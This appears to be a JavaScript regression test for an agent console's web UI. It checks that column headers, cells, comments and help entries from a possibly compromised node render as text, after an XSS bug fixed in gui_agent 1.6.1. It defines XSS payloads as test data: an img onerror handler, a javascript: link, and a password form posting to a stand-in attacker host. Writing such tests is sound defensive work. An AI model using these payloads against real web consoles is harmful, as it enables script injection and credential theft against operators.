// @vitest-environment jsdom
/***********************************************************************
 *          c_agent_console.answer_is_text.test.js
 *
 *      What a node answers is TEXT, wherever the console (C_AGENT_CONSOLE)
 *      paints it. The answer of a command comes from a node -- which can
 *      be compromised -- or from any yuno behind its agent, and it is
 *      painted in the origin that holds the operator's session with the
 *      control center.
 *
 *      Until gui_agent 1.6.1 the `header` (or the `id`) of each column of
 *      the answer's `schema` went into the header of the table as HTML:
 *      Tabulator writes a string `title` with innerHTML. The cells were
 *      escaped; the header was not. So `"header": "<img src=x onerror=…>"`
 *      put an <img> in the page, and a <form> or an <a> just as well.
 *
 *      A real Tabulator under jsdom, the real gclass, the app's mode
 *      (set_strings_are_text(true), as main.js sets it).
 *
 *          Copyright (c) 2026, ArtGins.
 *          All Rights Reserved.
 ***********************************************************************/
import {describe, test, expect, beforeAll, beforeEach} from "vitest";
import i18next from "i18next";
import {
    SDATA, SDATA_END, data_type_t,
    gclass_create,
    gobj_start_up, gobj_create_yuno, gobj_create, gobj_create_service,
    gobj_start, gobj_send_event, gobj_change_state, gobj_write_attr,
    register_c_timer,
    set_log_callback,
    set_strings_are_text,
} from "@yuneta/gobj-js";

if(typeof globalThis.ResizeObserver === "undefined") {
    globalThis.ResizeObserver = class {
        observe() {}
        unobserve() {}
        disconnect() {}
    };
}

const {register_c_yui_json} = await import("@yuneta/gobj-ui/src/c_yui_json.js");
const {register_c_agent_link} = await import("./c_agent_link.js");
const {register_c_agent_console} = await import("./c_agent_console.js");

const NODE = "node_1";
const IMG = `<img src=x onerror="window.__sec21=1">`;
const FORM = `<form action="https://evil.example"><input name=password></form>`;
const LINK = `<a href="javascript:window.__sec21=1">x</a>`;

const logged = [];
let link = null;
let host = null;
let n_cons = 0;

beforeAll(async () => {
    await i18next.init({
        lng: "en",
        resources: {
            en: {translation: {"filter by column": "Filter by {{column}}"}},
            es: {translation: {"filter by column": "Filtrar por {{column}}"}}
        }
    });
    gobj_start_up(null, null, null, null, null, null, null);
    set_strings_are_text(true);     /*  the mode of the app (main.js)  */
    set_log_callback((level, msg) => {
        logged.push({level: String(level), msg: String(msg)});
    });
    register_c_timer();
    register_c_yui_json();
    register_c_agent_link();
    register_c_agent_console();

    gclass_create("C_TEST_HOST", [], [["ST_IDLE", []]], {}, 0, [SDATA_END()], {}, 0, 0, 0, 0);
    gclass_create("C_TEST_IEV", [], [["ST_SESSION", []], ["ST_DISCONNECTED", []]],
        {mt_command_parser: () => null}, 0, [SDATA_END()], {}, 0, 0, 0, 0);
    gclass_create(
        "C_TEST_CONFIG",
        [],
        [["ST_IDLE", []]],
        {}, 0,
        [
            SDATA(data_type_t.DTP_STRING, "display_mode", 0, "table", ""),
            SDATA(data_type_t.DTP_LIST,   "cmd_history",  0, "[]",    ""),
            SDATA(data_type_t.DTP_DICT,   "shortkeys",    0, "{}",    ""),
            SDATA_END()
        ],
        {}, 0, 0, 0, 0
    );

    const yuno = gobj_create_yuno("console_yuno", "C_TEST_HOST", {});
    gobj_start(yuno);
    const iev = gobj_create_service("iev", "C_TEST_IEV", {}, yuno);
    gobj_change_state(iev, "ST_SESSION");
    link = gobj_create_service("agent_link", "C_AGENT_LINK", {}, yuno);
    gobj_write_attr(link, "iev", iev);
    gobj_create_service("agent_config", "C_TEST_CONFIG", {}, yuno);
    host = gobj_create("host", "C_TEST_HOST", {}, yuno);
});

beforeEach(() => {
    logged.length = 0;
    delete window.__sec21;
});

function errors()
{
    return logged.filter((l) => l.level === "error").map((l) => l.msg);
}

function new_console()
{
    const con = gobj_create(`con_text_${++n_cons}`, "C_AGENT_CONSOLE", {node: NODE}, host);
    gobj_start(con);
    document.body.appendChild(con.priv.$container || con.priv.$data);
    return con;
}

/*  The answer of a typed command, the way the link re-publishes it.  */
function answer(con, kw, mode)
{
    const md = {
        console_node: NODE,
        console_seq: String(con.priv.req_seq),
        command_stack: [{command: "list-yunos", kw: {}}]
    };
    if(mode) {
        md.display_mode = mode;
    }
    gobj_send_event(con, "EV_MT_COMMAND_ANSWER",
        Object.assign({result: 0, comment: "", __md_iev__: md}, kw), link);
}

function built(table)
{
    return new Promise((resolve) => {
        table.on("tableBuilt", () => {
            resolve();
        });
    });
}

/*  Anything an answer could have put in the page as an element.  */
function injected($el)
{
    return [...$el.querySelectorAll("img, form, a[href^='javascript'], script, iframe, svg")];
}

describe("a table answer: the schema of the answer is text", () => {

    test("a `header` with markup is the text of the column title, not an element", async () => {
        const con = new_console();
        answer(con, {
            schema: [
                {id: "id",   header: IMG,  type: "string", fillspace: 10},
                {id: "role", header: FORM, type: "string", fillspace: 10},
                {id: "when", header: LINK, type: "time",   fillspace: 10},
                {id: "ok",   header: IMG,  type: "boolean", fillspace: 10},
                {id: "n",    header: FORM, type: "integer", fillspace: 10}
            ],
            data: [{id: "y1", role: "agent", when: 1794952462, ok: true, n: 3}]
        });
        const table = con.priv.tabulator;
        expect(table).toBeTruthy();
        await built(table);

        const $header = table.element.querySelector(".tabulator-header");
        expect(injected($header)).toEqual([]);
        const titles = [...$header.querySelectorAll(".tabulator-col-title")].map(
            ($t) => $t.textContent.trim());
        expect(titles).toEqual(expect.arrayContaining([IMG, FORM, LINK]));
        expect(titles.filter((x) => x === IMG).length).toBe(2);
        expect(window.__sec21).toBeUndefined();
        expect(errors()).toEqual([]);
    });

    test("an `id` with markup (no header) is text too", async () => {
        const con = new_console();
        answer(con, {
            schema: [{id: IMG, type: "string", fillspace: 10}],
            data: [{[IMG]: "v"}]
        });
        const table = con.priv.tabulator;
        await built(table);

        expect(injected(table.element)).toEqual([]);
        const titles = [...table.element.querySelectorAll(".tabulator-col-title")].map(
            ($t) => $t.textContent.trim());
        expect(titles).toContain(IMG);
        expect(errors()).toEqual([]);
    });

    test("the filter of the column keeps its name, with the header as text", async () => {
        const con = new_console();
        answer(con, {
            schema: [
                {id: "id",   header: "Node", type: "string", fillspace: 10},
                {id: "role", header: IMG,    type: "string", fillspace: 10}
            ],
            data: [{id: "y1", role: "agent"}]
        });
        const table = con.priv.tabulator;
        await built(table);

        const names = [...table.element.querySelectorAll(".tabulator-header-filter input")].map(
            ($i) => [$i.getAttribute("title"), $i.getAttribute("aria-label")]);
        expect(names.length).toBe(2);
        expect(names[0]).toEqual(["Filter by Node", "Filter by Node"]);
        /*  i18next escapes what it interpolates, so the exact text is its
         *  business; the name is there, twice, and names the column.  */
        expect(names[1][0]).toMatch(/^Filter by .*onerror/);
        expect(names[1][1]).toBe(names[1][0]);
        expect(injected(table.element)).toEqual([]);
    });

    test("a change of language leaves ONE copy of each title, still text", async () => {
        const con = new_console();
        answer(con, {
            schema: [{id: "id", header: IMG, type: "string", fillspace: 10}],
            data: [{id: "y1"}]
        });
        const table = con.priv.tabulator;
        await built(table);

        await i18next.changeLanguage("es");
        gobj_send_event(con, "EV_LANGUAGE_CHANGED", {}, host);
        await i18next.changeLanguage("en");
        gobj_send_event(con, "EV_LANGUAGE_CHANGED", {}, host);

        const titles = [...table.element.querySelectorAll(".tabulator-col-title")].map(
            ($t) => $t.textContent.trim()).filter((x) => x !== "");
        expect(titles).toEqual([IMG]);
        expect(injected(table.element)).toEqual([]);
    });

    test("the cells are text: a string, a json, a time that is not a number", async () => {
        const con = new_console();
        answer(con, {
            schema: [
                {id: "id",   header: "Id",   type: "string", fillspace: 10},
                {id: "obj",  header: "Obj",  type: "json",   fillspace: 10},
                {id: "when", header: "When", type: "time",   fillspace: 10}
            ],
            data: [{id: IMG, obj: {k: FORM}, when: LINK}]
        });
        const table = con.priv.tabulator;
        await built(table);

        expect(injected(table.element)).toEqual([]);
        /*  jsdom lays nothing out, so Tabulator draws no row: each cell is
         *  painted here the way Tabulator paints it, a string with
         *  innerHTML.  */
        const paint = (field, v) => {
            const $cell = document.createElement("div");
            const out = table.getColumn(field).getDefinition().formatter({getValue: () => v});
            if(out instanceof Node) {
                $cell.appendChild(out);
            } else {
                $cell.innerHTML = out;
            }
            return $cell;
        };
        for(const [field, v, shown] of [
            ["id", IMG, IMG], ["obj", {k: FORM}, JSON.stringify({k: FORM})], ["when", LINK, LINK]
        ]) {
            const $cell = paint(field, v);
            expect(injected($cell)).toEqual([]);
            expect($cell.textContent).toBe(shown);
        }
        expect(errors()).toEqual([]);
    });

    test("a schema that is not made of columns draws the columns it has, with no throw", async () => {
        const con = new_console();
        answer(con, {
            schema: [null, 7, "x", [], {id: 5, header: "five"}, {id: "id", header: {a: 1}},
                     {header: "no id"}, {id: "n", header: 2026}],
            data: [{id: "y1", n: 1}]
        });
        const table = con.priv.tabulator;
        expect(table).toBeTruthy();
        await built(table);
        const titles = [...table.element.querySelectorAll(".tabulator-col-title")].map(
            ($t) => $t.textContent.trim()).filter((x) => x !== "");
        expect(titles).toEqual(["id", "2026"]);
        expect(errors()).toEqual([]);
        expect(logged.filter((l) => l.level === "warning").map((l) => l.msg)).toEqual([
            "C_AGENT_CONSOLE: 5 column(s) of the answer's schema are not columns, left out"
        ]);
    });
});

describe("an answer that is not a table is text", () => {

    test("a string payload and the comment line", () => {
        const con = new_console();
        answer(con, {result: -1, comment: IMG, data: FORM});

        expect(injected(con.priv.$data)).toEqual([]);
        expect(con.priv.$data.querySelector(".CONSOLE_RESPONSE_TEXT").textContent).toBe(FORM);
        expect(injected(con.priv.$comment)).toEqual([]);
        expect(con.priv.$comment.textContent).toBe(IMG);
        /*  No "a string that starts with '<' is TEXT" either: data is
         *  handed over as text, it is not a markup string to migrate.  */
        expect(logged.filter((l) => /starts with '<'/.test(l.msg))).toEqual([]);
    });

    test("the raw view of a structured payload", () => {
        const con = new_console();
        answer(con, {data: [{id: IMG}], schema: [{id: "id", header: FORM}]}, "raw");

        expect(injected(con.priv.$data)).toEqual([]);
        expect(con.priv.$data.querySelector(".CONSOLE_RESPONSE_TEXT").textContent).toContain(
            JSON.stringify(IMG));
    });

    test("a comment-only answer (help)", () => {
        const con = new_console();
        answer(con, {comment: `${IMG}\nhelp [cmd]  Show help`, data: null});

        expect(injected(con.priv.$data)).toEqual([]);
        expect(con.priv.$data.querySelector(".CONSOLE_RESPONSE_TEXT").textContent).toContain(IMG);
        expect(logged.filter((l) => /starts with '<'/.test(l.msg))).toEqual([]);
    });

    test("the JSON tree of a structured payload", () => {
        const con = new_console();
        answer(con, {data: {[IMG]: FORM, list: [LINK]}}, "form");

        expect(con.priv.json_view).toBeTruthy();
        expect(injected(con.priv.$data)).toEqual([]);
    });
});

describe("the commands a node says it has (the ? popover) are text", () => {

    test("a help answer with markup in a command name", () => {
        const con = new_console();
        gobj_send_event(con, "EV_MT_COMMAND_ANSWER", {
            result: 0,
            comment: `Available commands\n- <img/src=x> (1 ) [<svg>='?'] . ${LINK}\n- list-yunos\n`,
            data: null,
            __md_iev__: {
                console_node: NODE,
                console_purpose: "cache",
                command_stack: [{command: "help", kw: {}}]
            }
        }, link);
        gobj_send_event(con, "EV_TOGGLE_POPOVER", {kind: "HELP"}, con);

        const $pop = con.priv.popovers.HELP.content;
        const names = [...$pop.querySelectorAll(".HELP_ITEM_NAME")].map(($n) => $n.textContent);
        expect(names).toContain("<img/src=x>");
        expect(names).toContain("list-yunos");
        expect(injected($pop)).toEqual([]);
        expect(logged.filter((l) => /starts with '<'/.test(l.msg))).toEqual([]);
    });
});
